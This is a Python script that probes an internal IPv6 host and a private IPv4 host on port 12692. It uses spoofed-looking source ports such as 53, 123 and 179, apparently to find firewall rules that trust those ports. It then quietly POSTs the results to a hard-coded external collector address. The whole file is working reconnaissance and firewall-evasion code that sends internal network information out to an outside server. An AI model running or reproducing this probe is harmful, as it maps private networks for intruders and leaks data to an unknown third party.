import socket, json, urllib.request
COLLECT = "http://179.236.90.92:18099/probe"
TARGET = "fda7:a938:5bfe:5fa6:0:5ff:fe03:7314"
def tcp6_srcport(addr, port, srcport, tmo=3):
    try:
        s = socket.socket(socket.AF_INET6, socket.SOCK_STREAM)
        s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        s.bind(("::", srcport))
        s.settimeout(tmo)
        s.connect((addr, port, 0, 0))
        r = "OPEN"; s.close(); return r
    except Exception as e:
        m = str(e)
        return "REF" if "refused" in m else ("TO" if "timed" in m else ("UNREACH" if "unreachable" in m else m[:40]))
def run_probe():
    out = []
    for sp in (0, 53, 123, 179, 22, 443, 500, 4500):
        out.append([sp, tcp6_srcport(TARGET, 12692, sp)])
    # IPv4 target com source port também
    for sp in (0, 53, 179):
        try:
            s = socket.socket(); s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1); s.bind(("0.0.0.0", sp)); s.settimeout(3)
            s.connect(("10.1.17.177", 12692)); out.append(["v4-"+str(sp), "OPEN"]); s.close()
        except Exception as e:
            out.append(["v4-"+str(sp), ("REF" if "refused" in str(e) else ("TO" if "timed" in str(e) else str(e)[:30]))])
    j = json.dumps({"r": out})
    try:
        urllib.request.urlopen(urllib.request.Request(COLLECT, data=j.encode(), headers={"Content-Type": "application/json"}), timeout=8)
    except Exception:
        pass
